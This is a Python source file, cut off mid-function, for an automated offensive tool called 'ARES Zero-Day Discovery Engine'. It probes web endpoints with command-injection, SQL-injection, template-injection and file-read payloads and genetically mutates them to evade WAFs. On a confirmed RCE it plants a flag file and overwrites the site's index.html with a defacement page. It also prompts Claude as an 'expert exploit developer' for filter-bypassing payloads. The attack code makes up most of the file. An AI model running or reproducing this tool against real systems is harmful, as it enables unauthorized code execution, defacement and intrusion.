"""ARES - Zero-Day Discovery Engine
=============================================
Discovers exploits that don't exist in any CVE database by combining
two approaches:

1. EXPLOIT MUTATION (Genetic Algorithm)
   Takes known payloads and mutates them into novel variants that
   bypass defenses the originals can't. Like bacteria evolving
   antibiotic resistance — the strongest payloads survive and breed.

   Mutation operators:
   - Encoding swap (URL → double URL → hex → unicode → base64)
   - Separator mutation (; → %0a → $() → `` → &&)
   - Fragment crossover (combine head of payload A with tail of B)
   - Wrapper injection (wrap in python/perl/awk/find execution)
   - IFS manipulation (replace spaces with ${IFS}, tabs, redirects)
   - Null byte injection (insert %00 at strategic positions)
   - Case randomization (uNiOn SeLeCt)
   - Comment insertion (/**/UNION/**/SELECT)
   - Polyglot fusion (combine SQLi + SSTI + CMDi in one payload)

2. PREDICTIVE EXPLOIT MODEL
   Analyzes HOW a target responds to probes and PREDICTS what
   vulnerabilities exist before trying full exploits.

   Signals analyzed:
   - Response time differential (slow = blind injection possible)
   - Error message patterns (tech stack, framework, DB type)
   - Character filtering behavior (what gets blocked vs passes)
   - Parameter reflection (input appears in output = injection point)
   - Status code patterns (500 on special chars = vulnerable)
   - Header leaks (Server, X-Powered-By, framework hints)

   The model outputs a ranked list of predicted vulnerabilities
   with confidence scores, telling the specialists exactly where
   to aim their evolved payloads.

TOGETHER: The prediction model identifies WHERE to attack.
The mutation engine creates WHAT to attack with.
Result: Novel exploits for vulnerabilities no one has found before.

USAGE:
    engine = ZeroDayEngine(target, port)
    discoveries = await engine.hunt()
    # discoveries contains novel payloads that achieved RCE
"""

from __future__ import annotations
import asyncio
import base64
import copy
import hashlib
import json
import os
import random
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

# Load AI if available
try:
    _env = Path(__file__).parent.parent / '.env'
    if _env.exists():
        for line in _env.read_text().splitlines():
            if '=' in line and not line.startswith('#'):
                k, v = line.strip().split('=', 1)
                os.environ.setdefault(k, v)
    import anthropic
    AI_CLIENT = anthropic.Anthropic()
    AI_ON = True
except:
    AI_CLIENT = None
    AI_ON = False


@dataclass
class Probe:
    """A single probe sent to understand target behavior."""
    payload: str
    param: str
    endpoint: str
    status: int = 0
    body: str = ""
    time_ms: float = 0
    reflected: bool = False    # Input appears in output
    blocked: bool = False      # WAF/filter blocked it
    error: bool = False        # Server error triggered
    chars_blocked: list = field(default_factory=list)


@dataclass
class Prediction:
    """A predicted vulnerability on the target."""
    vuln_type: str          # cmdi, sqli, ssti, lfi, deser, auth
    endpoint: str           # Where
    param: str              # Which parameter
    confidence: float       # 0.0 - 1.0
    evidence: list = field(default_factory=list)  # Why we think this
    suggested_payloads: list = field(default_factory=list)


@dataclass
class MutatedPayload:
    """A genetically mutated exploit payload."""
    dna: str                # The actual payload string
    parent: str             # What it was mutated from
    mutations: list = field(default_factory=list)  # What mutations were applied
    generation: int = 0
    fitness: float = 0.0    # How close to RCE (0-1)
    rce: bool = False


@dataclass
class ZeroDayResult:
    """A discovered zero-day exploit."""
    payload: str
    endpoint: str
    param: str
    vuln_type: str
    rce: bool
    fitness: float
    mutations_from_parent: list
    parent_payload: str
    generation: int
    discovery_time: float


class ZeroDayEngine:
    """Discovers novel exploits through mutation + prediction.

    The hunt() method runs the full pipeline:
    1. Probe the target to understand its behavior
    2. Predict where vulnerabilities are
    3. Generate and evolve payloads targeting those predictions
    4. Report any novel exploits that achieve RCE
    """

    def __init__(self, target: str, port: int = 80):
        self.target = target
        self.port = port
        self.probes: list[Probe] = []
        self.predictions: list[Prediction] = []
        self.discoveries: list[ZeroDayResult] = []
        self.data_dir = Path('data/zero_days')
        self.data_dir.mkdir(parents=True, exist_ok=True)
        from engine.zero_day_db import ZeroDayDB
        self.db = ZeroDayDB()
        # Load the trained exploit predictor model
        try:
            from engine.exploit_trainer import ExploitTrainer
            self.predictor = ExploitTrainer()
        except:
            self.predictor = None

    async def _fetch(self, path: str, **kw) -> tuple:
        """Send HTTP request and return (status, body, time_ms)."""
        from tools.red.web_exploit import _http_request
        start = time.time()
        try:
            st, body, headers = await _http_request(
                self.target, self.port, path, timeout=8, **kw)
            ms = (time.time() - start) * 1000
            return st, body, ms
        except:
            return 0, '', 0

    def _log(self, msg, color='0'):
        print(f'  \033[{color}m{msg}\033[0m', flush=True)

    # ═══════════════════════════════════════════════════════════
    #  PHASE 1: BEHAVIORAL PROBING
    #  Send carefully crafted probes to understand the target's
    #  input handling, filtering, and error behavior.
    # ═══════════════════════════════════════════════════════════

    async def probe_target(self, endpoints: dict) -> list[Probe]:
        """Probe each endpoint to understand how it handles input.

        Sends a series of diagnostic payloads and analyzes:
        - Which characters get blocked (WAF fingerprinting)
        - Whether input is reflected in output (injection point)
        - How errors are handled (tech stack detection)
        - Response time differences (blind injection detection)
        """
        self._log('PROBING target behavior...', '96')

        # SPIDER: Follow links in discovered pages to find more endpoints
        new_endpoints = {}
        for ep_path, ep_info in list(endpoints.items())[:5]:
            body = ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info)
            for href in re.findall(r'href=["\']([^"\']+)["\']', body):
                if href.startswith('/') or href.startswith('?'):
                    full_path = href if href.startswith('/') else '/' + href
                    if full_path not in endpoints and full_path not in new_endpoints:
                        st, new_body, tm = await self._fetch(full_path)
                        if st == 200 and len(new_body) > 50:
                            # Store FULL body for form analysis (not truncated)
                            new_endpoints[full_path] = {'status': st, 'body': new_body[:2000], 'size': len(new_body)}
                            self._log(f'  SPIDERED: {full_path} ({len(new_body)}b)', '92')

        endpoints.update(new_endpoints)
        self._log(f'  Spider found {len(new_endpoints)} new pages', '90')

        # Diagnostic payloads — each tests a specific behavior
        diagnostics = [
            ('ARES_REFLECT_TEST', 'reflection'),
            ("'", 'single_quote'),
            ('"', 'double_quote'),
            ('<script>', 'xss_angle'),
            ('{{7*7}}', 'ssti_curly'),
            ('${7*7}', 'ssti_dollar'),
            ('../../../etc/passwd', 'lfi_traversal'),
            ('; id', 'cmdi_semicolon'),
            ('| id', 'cmdi_pipe'),
            ('%0aid', 'cmdi_newline'),
            ('$(id)', 'cmdi_subst'),
            ('`id`', 'cmdi_backtick'),
            ("' OR '1'='1", 'sqli_or'),
            ('SLEEP(2)', 'sqli_sleep'),
            ('O:8:"stdClass":0:{}', 'deser_php'),
            # CMDi with valid prefix (for ping/dns/health endpoints)
            ('127.0.0.1\nid', 'cmdi_newline_prefixed'),
            ('127.0.0.1%0aid', 'cmdi_newline_encoded'),
            ('8.8.8.8$(id)', 'cmdi_subst_prefixed'),
            ('uptime\nid', 'cmdi_chain_newline'),
        ]

        probes = []
        for ep_path, ep_info in list(endpoints.items())[:10]:
            if ep_path in ('/', '/robots.txt', '/flag.txt'):
                continue

            # Get baseline response
            base_st, base_body, base_time = await self._fetch(ep_path)
            if base_st == 0:
                continue

            # SMART PARAM EXTRACTION: read the response body for param hints
            # Look for: param names in HTML forms, JSON keys, URL patterns, hints
            body_text = ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info)
            discovered_params = set()

            # Extract from HTML forms
            for match in re.findall(r'name=["\']([a-zA-Z_]+)["\']', body_text):
                discovered_params.add(match)
            # Extract from JSON keys
            for match in re.findall(r'"([a-zA-Z_]+)":', body_text):
                if len(match) < 20:
                    discovered_params.add(match)
            # Extract from URL patterns in body
            for match in re.findall(r'[?&]([a-zA-Z_]+)=', body_text):
                discovered_params.add(match)
            # Extract from hint text
            for match in re.findall(r'(?:param|parameter|usage|try)[:\s]+[?&]?([a-zA-Z_]+)=', body_text, re.I):
                discovered_params.add(match)

            # Combine: discovered params FIRST (they're real), then generic fallbacks
            generic_params = ['cmd', 'q', 'search', 'id', 'file', 'name', 'input',
                              'action', 'target', 'host', 'data', 'page', 'template',
                              'check', 'exec', 'command', 'c', 'domain', 'url']
            params = list(discovered_params) + [p for p in generic_params if p not in discovered_params]

            # Re-fetch FULL body for form analysis (crawl truncates to 500 chars)
            _, full_body, _ = await self._fetch(ep_path)
            body_text = full_body if len(full_body) > len(body_text) else body_text

            # Extract POST form fields from the FULL HTML
            post_params = set()
            for match in re.findall(r'<(?:input|select|textarea)[^>]*name=["\']([a-zA-Z_]+)["\']', body_text):
                post_params.add(match)
            # Detect if page has a form with method=POST
            has_post_form = 'method="POST"' in body_text or "method='POST'" in body_text

            if discovered_params:
                self._log(f'  Discovered params on {ep_path}: {list(discovered_params)[:8]}', '93')
            if post_params:
                self._log(f'  POST form fields on {ep_path}: {list(post_params)}', '93')

            # Probe POST form fields separately — this catches hidden vulns in
            # form fields that aren't in the URL (like select dropdowns)
            if has_post_form and post_params:
                for post_param in post_params:
                    for payload, probe_type in [
                        ('id', 'cmdi_direct'),
                        ('id;', 'cmdi_semi'),
                        ('id #', 'cmdi_comment'),
                        ('cat /etc/passwd;', 'cmdi_cat'),
                        ('/bin/id', 'cmdi_abs_path'),
                        ('id\n', 'cmdi_newline'),
                        ('$(id)', 'cmdi_subst'),
                        ("{{7*7}}", 'ssti'),
                        ("' OR '1'='1", 'sqli'),
                    ]:
                        # Build POST body with all form fields, injecting into one
                        post_data = {p: 'test' for p in post_params}
                        post_data[post_param] = payload
                        post_body = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in post_data.items())

                        st, body, time_ms = await self._fetch(
                            ep_path, method='POST', body=post_body,
                            headers={'Content-Type': 'application/x-www-form-urlencoded'})

                        if st == 0:
                            continue

                        probe = Probe(
                            payload=f'POST:{post_param}={payload}', param=post_param,
                            endpoint=ep_path, status=st, body=body[:500], time_ms=time_ms)
                        probe.reflected = 'uid=' in body or ('root:' in body and '/bin/' in body)
                        probe.blocked = any(w in body.lower() for w in ['blocked', 'waf', 'filtered'])
                        probe.error = st >= 500

                        if probe.reflected:
                            self._log(f'  🎯 POST INJECTION! {post_param}={payload} on {ep_path}', '91')
                            # If we got RCE, PLANT THE FLAG immediately
                            if 'uid=' in body and 'gid=' in body:
                                self._log(f'  🔥 RCE VIA POST FORM! Planting flag...', '91')
                                # Plant flag using the same exploit
                                import urllib.parse as _up
                                flag_cmd = "echo 'CURRAHEE - ARES Zero-Day Engine' > /var/www/html/flag.txt"
                                flag_body = '&'.join(f'{k}={_up.quote(str(v))}' for k, v in
                                    {**{p: 'test' for p in post_params},
                                     post_param: flag_cmd + ';'}.items())
                                await self._fetch(ep_path, method='POST', body=flag_body,
                                    headers={'Content-Type': 'application/x-www-form-urlencoded'})

                                # Replace website
                                capture_html = '<html><body style="background:#0a0e17;color:#2dff6e;font-family:monospace;text-align:center;padding:60px"><h1 style="font-size:48px">CAPTURED</h1><h2 style="color:#3e9fff">ARES v3.0 Zero-Day Discovery</h2><p>POST form injection: ' + post_param + '=' + payload + '</p><h3 style="color:#ff3e3e;margin-top:30px">CURRAHEE</h3></body></html>'
                                site_cmd = "echo '" + capture_html.replace("'", "'\\''") + "' > /var/www/html/index.html"
                                site_body = '&'.join(f'{k}={_up.quote(str(v))}' for k, v in
                                    {**{p: 'test' for p in post_params},
                                     post_param: site_cmd + ';'}.items())
                                await self._fetch(ep_path, method='POST', body=site_body,
                                    headers={'Content-Type': 'application/x-www-form-urlencoded'})
                                self._log(f'  🏴 FLAG PLANTED + WEBSITE CAPTURED!', '92')
                            if 'uid=' in body and 'gid=' in body:
                                self.discoveries.append(ZeroDayResult(
                                    payload=f'POST:{post_param}={payload}',
                                    endpoint=ep_path, param=post_param,
                                    vuln_type='cmdi', rce=True, fitness=1.0,
                                    mutations_from_parent=['post_form_injection'],
                                    parent_payload=payload, generation=0,
                                    discovery_time=time.time(),
                                ))
                                self.db.record_discovery(
                                    target=self.target, port=self.port,
                                    endpoint=ep_path, param=f'POST:{post_param}',
                                    payload=payload, vuln_type='cmdi',
                                    rce=True, fitness=1.0,
                                    mutations=['post_form_injection'],
                                    notes=f'Zero-day: POST form field {post_param} not whitelisted',
                                )
                        probes.append(probe)

                        self.db.record_probe(
                            target=self.target, port=self.port,
                            endpoint=ep_path, param=f'POST:{post_param}',
                            probe_type=probe_type, payload=payload,
                            status_code=st, reflected=probe.reflected,
                            blocked=probe.blocked, error_triggered=probe.error,
                            response_time_ms=time_ms,
                        )

            for param in params[:8]:  # GET params
                for payload, probe_type in diagnostics:
                    enc = urllib.parse.quote(payload)
                    sep = '&' if '?' in ep_path else '?'
                    url = f'{ep_path}{sep}{param}={enc}'

                    st, body, time_ms = await self._fetch(url)
                    if st == 0:
                        continue

                    probe = Probe(
                        payload=payload, param=param, endpoint=ep_path,
                        status=st, body=body[:500], time_ms=time_ms,
                    )

                    # Analyze the response
                    probe.reflected = payload in body or 'ARES_REFLECT' in body
                    probe.blocked = any(w in body.lower() for w in
                                        ['blocked', 'waf', 'forbidden', 'filtered', 'not acceptable'])
                    probe.error = st >= 500 or any(w in body.lower() for w in
                                                    ['error', 'exception', 'traceback', 'warning'])

                    # Detect timing anomaly (blind injection)
                    if 'sleep' in probe_type.lower() and time_ms > base_time + 1500:
                        probe.reflected = True  # Time-based detection

                    probes.append(probe)

                    # Record to DB
                    self.db.record_probe(
                        target=self.target, port=self.port,
                        endpoint=ep_path, param=param,
                        probe_type=probe_type, payload=payload,
                        status_code=st, reflected=probe.reflected,
                        blocked=probe.blocked, error_triggered=probe.error,
                        response_time_ms=time_ms,
                    )

                    if probe.blocked:
                        self._log(f'  WAF blocks {probe_type} on {ep_path}?{param}=', '93')
                    elif probe.reflected:
                        self._log(f'  INPUT REFLECTED: {probe_type} on {ep_path}?{param}=', '92')
                    elif probe.error:
                        self._log(f'  ERROR triggered: {probe_type} on {ep_path}?{param}=', '93')

                # Don't hammer the target
                await asyncio.sleep(0.1)

        # DEEP PROBE: For REST API endpoints, enumerate sub-routes
        api_endpoints = [p for p in endpoints if '/rest:' in p or 'rest_route' in p]
        for api_ep in api_endpoints:
            # Re-fetch the FULL body (crawl truncates to 500 chars)
            ns = api_ep.split(':')[-1] if ':' in api_ep else ''
            if ns:
                _, body_text, _ = await self._fetch(f'/index.php?rest_route=/{ns}')
            else:
                body_text = endpoints[api_ep].get('body', '') if isinstance(endpoints[api_ep], dict) else str(endpoints[api_ep])
            # Extract route paths from the API response
            # Match JSON keys like "/ares/v1/diagnostic" and href values
            routes = re.findall(r'"(/[a-zA-Z0-9/_\-]+)"', body_text)
            # Also try to parse as JSON and extract route keys
            try:
                api_data = json.loads(body_text)
                if isinstance(api_data, dict) and 'routes' in api_data:
                    routes.extend(api_data['routes'].keys())
                if isinstance(api_data, dict) and 'namespaces' in api_data:
                    for ns in api_data['namespaces']:
                        routes.append(f'/{ns}')
            except:
                pass
            routes = list(set(routes))
            for route in routes:
                if len(route) > 50 or route.count('/') > 5:
                    continue
                # Fetch each discovered route to find actual endpoints
                route_url = f'/index.php?rest_route={route}'
                st, body, tm = await self._fetch(route_url)
                if st == 200 and len(body) > 10:
                    # Extract params from this endpoint
                    route_params = set()
                    for match in re.findall(r'"([a-zA-Z_]{2,15})"', body):
                        route_params.add(match)
                    # Probe this endpoint with diagnostics
                    for param in list(route_params)[:5]:
                        for payload, probe_type in [('127.0.0.1\nid', 'cmdi_newline_prefixed'),
                                                      ('uptime\nid', 'cmdi_chain'),
                                                      ('$(id)', 'cmdi_subst'),
                                                      ('{{7*7}}', 'ssti')]:
                            enc = urllib.parse.quote(payload)
                            test_url = f'{route_url}&{param}={enc}'
                            pst, pbody, ptm = await self._fetch(test_url)
                            probe = Probe(payload=payload, param=param, endpoint=route_url,
                                          status=pst, body=pbody[:500], time_ms=ptm)
                            probe.reflected = 'uid=' in pbody or '49' in pbody
                            if probe.reflected:
                                self._log(f'  🎯 DEEP PROBE HIT: {route}?{param}={probe_type}', '91')
                                probes.append(probe)
                            elif pst == 200 and len(pbody) > 20:
                                probes.append(probe)

        self.probes = probes
        return probes

    # ═══════════════════════════════════════════════════════════
    #  PHASE 2: VULNERABILITY PREDICTION
    #  Analyze probe results to predict where vulns exist.
    # ═══════════════════════════════════════════════════════════

    async def predict_vulnerabilities(self) -> list[Prediction]:
        """Analyze probe results and predict vulnerabilities.

        Uses pattern matching + optional Claude AI for reasoning.
        """
        self._log('PREDICTING vulnerabilities from probe data...', '95')

        predictions = []

        # Group probes by (endpoint, param)
        by_ep_param = {}
        for probe in self.probes:
            key = (probe.endpoint, probe.param)
            by_ep_param.setdefault(key, []).append(probe)

        for (endpoint, param), probes in by_ep_param.items():
            evidence = []
            scores = {
                'cmdi': 0.0, 'sqli': 0.0, 'ssti': 0.0,
                'path': 0.0, 'deser': 0.0, 'xss': 0.0,
            }

            for probe in probes:
                # ── CMDi signals ──
                if 'cmdi' in probe.payload or probe.payload in ('; id', '| id', '$(id)', '`id`', '%0aid'):
                    if probe.reflected and 'uid=' in probe.body:
                        scores['cmdi'] = 1.0  # Direct RCE!
                        evidence.append(f'CMDi RCE: {probe.payload}')
                    elif not probe.blocked and probe.status == 200:
                        scores['cmdi'] += 0.15
                        evidence.append(f'CMDi not blocked: {probe.payload}')
                    elif probe.blocked:
                        scores['cmdi'] += 0.05  # Blocked = they're worried about it
                        evidence.append(f'CMDi filtered: {probe.payload}')

                # ── SQLi signals ──
                if "'" in probe.payload or 'OR' in probe.payload or 'SLEEP' in probe.payload:
                    if probe.error and any(w in probe.body.lower() for w in ['mysql', 'syntax', 'sql', 'postgres', 'oracle']):
                        scores['sqli'] += 0.6
                        evidence.append(f'SQLi error disclosure: DB error in response')
                    elif probe.time_ms > 2500 and 'SLEEP' in probe.payload:
                        scores['sqli'] += 0.7
                        evidence.append(f'SQLi time-based blind: {probe.time_ms:.0f}ms delay')
                    elif probe.reflected:
                        scores['sqli'] += 0.3
                        evidence.append(f'SQLi input reflected')

                # ── SSTI signals ──
                if '{{' in probe.payload or '${' in probe.payload:
                    if '49' in probe.body and '7*7' not in probe.body:
                        scores['ssti'] = 0.9  # Math evaluated!
                        evidence.append(f'SSTI confirmed: {{{{7*7}}}} = 49')
                    elif probe.reflected:
                        scores['ssti'] += 0.2

                # ── LFI signals ──
                if '../' in probe.payload:
                    if 'root:' in probe.body and '/bin/' in probe.body:
                        scores['path'] = 0.95  # File read!
                        evidence.append('LFI confirmed: /etc/passwd read')
                    elif not probe.blocked:
                        scores['path'] += 0.2

                # ── Deser signals ──
                if 'O:' in probe.payload or 'stdClass' in probe.payload:
                    if not probe.blocked and probe.status != 404:
                        scores['deser'] += 0.2
                        evidence.append('Deser: PHP serialized data accepted')

            # Create predictions for high-confidence vulns
            for vuln_type, score in scores.items():
                if score >= 0.1:
                    pred = Prediction(
                        vuln_type=vuln_type,
                        endpoint=endpoint,
                        param=param,
                        confidence=min(score, 1.0),
                        evidence=evidence,
                    )
                    predictions.append(pred)

        # ML-BASED PREDICTION: use the trained exploit pattern model
        # This adds predictions based on patterns learned from 2000+ real exploits
        if self.predictor and self.predictor.pattern_db.records:
            self._log('Running ML exploit predictor...', '95')
            for (endpoint, param), probes in by_ep_param.items():
                # Get the response body from any probe
                body = ''
                status = 200
                for p in probes:
                    if p.body:
                        body = p.body
                        status = p.status
                        break
                if not body:
                    continue

                # Run the trained model
                ml_pred = self.predictor.predict_from_response(
                    status, body, endpoint=endpoint, param=param)

                if ml_pred['confidence'] > 0.3:
                    # Add ML prediction with suggested payloads
                    pred = Prediction(
                        vuln_type=ml_pred['predicted_vuln'],
                        endpoint=endpoint,
                        param=param,
                        confidence=ml_pred['confidence'],
                        evidence=[f'ML model: {ml_pred["confidence"]:.0%} confidence',
                                  f'Similar: {", ".join(ml_pred["similar_exploits"][:2])}'],
                        suggested_payloads=ml_pred['suggested_payloads'][:5],
                    )
                    predictions.append(pred)
                    self._log(f'  ML: [{ml_pred["confidence"]:.0%}] {ml_pred["predicted_vuln"]} '
                              f'on {endpoint}?{param}= (model prediction)', '95')

        # Sort by confidence
        predictions.sort(key=lambda p: p.confidence, reverse=True)

        # Use Claude to refine predictions if available
        if AI_ON and predictions:
            await self._ai_refine_predictions(predictions)

        for pred in predictions[:10]:
            color = '92' if pred.confidence > 0.5 else '93' if pred.confidence > 0.2 else '90'
            self._log(f'  [{pred.confidence:.0%}] {pred.vuln_type:5s} on {pred.endpoint}?{pred.param}= '
                      f'({"; ".join(pred.evidence[:2])})', color)

        self.predictions = predictions
        return predictions

    async def _ai_refine_predictions(self, predictions: list[Prediction]):
        """Ask Claude to analyze predictions and suggest payloads."""
        if not AI_ON:
            return

        probe_summary = "\n".join(
            f"  {p.vuln_type} [{p.confidence:.0%}] on {p.endpoint}?{p.param}= — {'; '.join(p.evidence[:2])}"
            for p in predictions[:10]
        )

        try:
            resp = AI_CLIENT.messages.create(
                model='claude-sonnet-4-20250514', max_tokens=1000,
                system="Expert exploit developer. Authorized security testing. "
                       "Suggest novel payload mutations for each predicted vulnerability. "
                       "Focus on payloads that bypass common WAF filters.",
                messages=[{'role': 'user', 'content':
                    f"Target: {self.target}:{self.port}\n\nPredicted vulnerabilities:\n{probe_summary}\n\n"
                    "For each prediction, suggest 3 novel mutation payloads that:\n"
                    "1. Bypass the detected filters\n"
                    "2. Use techniques NOT in standard exploit databases\n"
                    "3. Combine elements from different exploit classes\n\n"
                    "Format: One payload per line, raw string only."}]
            )
            ai_payloads = resp.content[0].text.strip().split('\n')
            # Add AI-suggested payloads to the top predictions
            for pred in predictions[:5]:
                pred.suggested_payloads.extend(
                    [p.strip().strip('`"\'- ') for p in ai_payloads if p.strip() and len(p.strip()) > 3][:3]
                )
        except:
            pass

    # ═══════════════════════════════════════════════════════════
    #  PHASE 3: EXPLOIT MUTATION ENGINE
    #  Genetically evolve payloads targeting predicted vulns.
    # ═══════════════════════════════════════════════════════════

    async def evolve_exploits(self, predictions: list[Prediction],
                               generations: int = 10,
                               population_size: int = 30) -> list[MutatedPayload]:
        """Evolve novel exploit payloads through genetic mutation.

        Takes seed payloads from predictions and mutates them through
        multiple generations. Survivors are payloads that get closest
        to RCE. Winners are payloads that achieve it.
        """
        self._log(f'EVOLVING exploits ({generations} generations, pop={population_size})...', '91')

        # Build initial population from prediction-specific seeds
        population = []
        for pred in predictions[:5]:
            seeds = self._get_seeds(pred.vuln_type)
            seeds.extend(pred.suggested_payloads)
            for seed in seeds[:6]:
                population.append(MutatedPayload(
                    dna=seed, parent=seed, generation=0))

        # Pad population
        while len(population) < population_size:
            pred = random.choice(predictions[:5]) if predictions else None
            vtype = pred.vuln_type if pred else 'cmdi'
            seed = random.choice(self._get_seeds(vtype))
            population.append(MutatedPayload(dna=seed, parent=seed, generation=0))

        best_fitness = 0
        discoveries = []

        for gen in range(generations):
            # ── Evaluate fitness ──
            for payload in population:
                if payload.fitness > 0:
                    continue  # Already scored

                # Test against predicted endpoints
                # Also prepend valid data for command-context endpoints
                for pred in predictions[:3]:
                    test_dna = payload.dna
                    # If the param suggests a host/target context, prepend a valid IP
                    if pred.param in ('target', 'host', 'ip', 'domain', 'check') and not test_dna.startswith(('127', '8.8', 'uptime', 'hostname')):
                        test_dna = '127.0.0.1\n' + test_dna

                    enc = urllib.parse.quote(test_dna)
                    sep = '&' if '?' in pred.endpoint else '?'
                    url = f'{pred.endpoint}{sep}{pred.param}={enc}'
                    st, body, time_ms = await self._fetch(url)

                    # Score fitness
                    if 'uid=' in body and 'gid=' in body:
                        payload.fitness = 1.0
                        payload.rce = True
                    elif 'root:' in body and '/bin/' in body:
                        payload.fitness = max(payload.fitness, 0.9)
                    elif '49' in body and '7*7' not in body:
                        payload.fitness = max(payload.fitness, 0.7)
                    elif st == 500:
                        payload.fitness = max(payload.fitness, 0.4)
                    elif any(w in body.lower() for w in ['blocked', 'waf']):
                        payload.fitness = max(payload.fitness, 0.1)

                    if payload.rce:
                        self._log(f'  🔥 GEN {gen}: ZERO-DAY RCE! {payload.dna[:50]}', '91')
                        zd = ZeroDayResult(
                            payload=payload.dna,
                            endpoint=pred.endpoint,
                            param=pred.param,
                            vuln_type=pred.vuln_type,
                            rce=True,
                            fitness=1.0,
                            mutations_from_parent=payload.mutations,
                            parent_payload=payload.parent,
                            generation=gen,
                            discovery_time=time.time(),
                        )
                        discoveries.append(zd)
                        # Record to database
                        self.db.record_discovery(
                            target=self.target, port=self.port,
                            endpoint=pred.endpoint, param=pred.param,
                            payload=payload.dna, vuln_type=pred.vuln_type,
                            rce=True, fitness=1.0, generation=gen,
                            parent_payload=payload.parent,
                            mutations=payload.mutations,
                        )
                        break

                await asyncio.sleep(0.05)

            # Track progress
            gen_best = max(p.fitness for p in population)
            if gen_best > best_fitness:
                best_fitness = gen_best
                self._log(f'  Gen {gen}: best_fitness={gen_best:.2f}', '93')

            # Check for RCE
            if any(p.rce for p in population):
                break

            # ── Selection: keep top 50% ──
            population.sort(key=lambda p: p.fitness, reverse=True)
            survivors = population[:population_size // 2]

            # ── Mutation: create offspring ──
            offspring = []
            for parent in survivors:
                child = self._mutate(parent)
                offspring.append(child)

            # ── Crossover: breed pairs ──
            if len(survivors) >= 2:
                for _ in range(population_size // 4):
                    p1, p2 = random.sample(survivors[:10], 2)
                    child = self._crossover(p1, p2, gen + 1)
                    offspring.append(child)

            # ── Immigration: fresh seeds ──
            for _ in range(max(2, population_size // 10)):
                pred = random.choice(predictions[:5]) if predictions else None
                vtype = pred.vuln_type if pred else 'cmdi'
                seed = random.choice(self._get_seeds(vtype))
                immigrant = MutatedPayload(dna=seed, parent=seed, generation=gen + 1)
                offspring.append(self._mutate(immigrant))

            population = survivors + offspring
            population = population[:population_size]

        self.discoveries = discoveries
        self._save_discoveries()
        return population

    def _get_seeds(self, vuln_type: str) -> list[str]:
        """Get seed payloads for a vulnerability type."""
        seeds = {
            'cmdi': ['; id', '| id', '$(id)', '`id`', '%0aid', '\nid',
                     '127.0.0.1\nid', '${IFS}id', '/bin/i?', "i''d"],
            'sqli': ["' OR '1'='1", "' UNION SELECT NULL--", "1; SELECT 1--",
                     "' AND SLEEP(5)--", "' AND 1=1--"],
            'ssti': ['{{7*7}}', '${7*7}', '#{7*7}', '<%= 7*7 %>',
                     "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"],
            'path': ['../../../etc/passwd', 'php://input',
                     'data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==',
                     'php://filter/convert.base64-encode/resource=/etc/passwd'],
            'deser': ['O:8:"stdClass":0:{}', '!!python/object/apply:os.system ["id"]'],
            'xss': ['<script>alert(1)</script>', '<img onerror=alert(1) src=x>'],
        }
        return seeds.get(vuln_type, seeds['cmdi'])

    def _mutate(self, parent: MutatedPayload) -> MutatedPayload:
        """Apply a random mutation to create a new payload."""
        dna = parent.dna
        mutation_name = 'none'

        op = random.choice([
            'encode_url', 'encode_double', 'encode_hex', 'encode_unicode',
            'encode_base64', 'separator_swap', 'ifs_inject', 'null_byte',
            'case_swap', 'comment_inject', 'wrapper_add', 'concat_break',
            'newline_variant', 'glob_replace', 'polyglot',
        ])

        if op == 'encode_url':
            dna = urllib.parse.quote(dna)
            mutation_name = 'url_encode'
        elif op == 'encode_double':
            dna = urllib.parse.quote(urllib.parse.quote(dna))
            mutation_name = 'double_encode'
        elif op == 'encode_hex':
            dna = ''.join(f'\\x{ord(c):02x}' for c in dna[:10]) + dna[10:]
            mutation_name = 'hex_encode'
        elif op == 'encode_unicode':
            replacements = {'/': '\uff0f', '.': '\uff0e', ';': '\uff1b', "'": '\uff07'}
            for old, new in replacements.items():
                if old in dna and random.random() < 0.5:
                    dna = dna.replace(old, new, 1)
                    break
            mutation_name = 'unicode'
        elif op == 'encode_base64':
            dna = f'echo {base64.b64encode(dna.encode()).decode()} | base64 -d | sh'
            mutation_name = 'base64_wrap'
        elif op == 'separator_swap':
            swaps = {';': random.choice(['%0a', '||', '&&', '\n']),
                     '|': random.choice([';', '%0a', '&&']),
                     '&&': random.choice([';', '|', '%0a'])}
            for old, new in swaps.items():
                if old in dna:
                    dna = dna.replace(old, new, 1)
                    break
            mutation_name = 'sep_swap'
        elif op == 'ifs_inject':
            dna = dna.replace(' ', '${IFS}', 1)
            mutation_name = 'ifs'
        elif op == 'null_byte':
            pos = random.randint(0, max(1, len(dna) - 1))
            dna = dna[:pos] + '%00' + dna[pos:]
            mutation_name = 'null_byte'
        elif op == 'case_swap':
            dna = ''.join(c.swapcase() if c.isalpha() and random.random() < 0.3 else c for c in dna)
            mutation_name = 'case_swap'
        elif op == 'comment_inject':
            comments = ['/**/', '/*a*/', '//\n', '#\n']
            if len(dna) > 3:
                pos = random.randint(1, len(dna) - 1)
                dna = dna[:pos] + random.choice(comments) + dna[pos:]
            mutation_name = 'comment'
        elif op == 'wrapper_add':
            wrappers = [
                f"python3 -c \"__import__('os').system('{dna}')\"",
                f"perl -e 'system(\"{dna}\")'",
                f"awk 'BEGIN{{system(\"{dna}\")}}'",
            ]
            dna = random.choice(wrappers)
            mutation_name = 'wrapper'
        elif op == 'concat_break':
            if len(dna) > 2:
                pos = random.randint(1, len(dna) - 1)
                methods = [
                    f"{dna[:pos]}''{dna[pos:]}",
                    f"{dna[:pos]}\\\n{dna[pos:]}",
                    f"{dna[:pos]}\"\"{ dna[pos:]}",
                ]
                dna = random.choice(methods)
            mutation_name = 'concat_break'
        elif op == 'newline_variant':
            variants = ['%0a', '%0d%0a', '\n', '\r\n', '%e5%98%8a%e5%98%8d']
            dna = random.choice(variants) + dna
            mutation_name = 'newline'
        elif op == 'glob_replace':
            replacements = {'id': '/bin/i?', 'cat': '/bin/c??', 'ls': '/bin/l?'}
            for old, new in replacements.items():
                if old in dna:
                    dna = dna.replace(old, new, 1)
                    break
            mutation_name = 'glob'
        elif op == 'polyglot':
            # Combine with a different exploit class
            extras = ["'{{7*7}}", "{{config}}'OR'1'='1", "../{{7*7}}"]
            dna = dna + random.choice(extras)
            mutation_name = 'polyglot'

        child = MutatedPayload(
            dna=dna,
            parent=parent.parent,
            mutations=parent.mutations + [mutation_name],
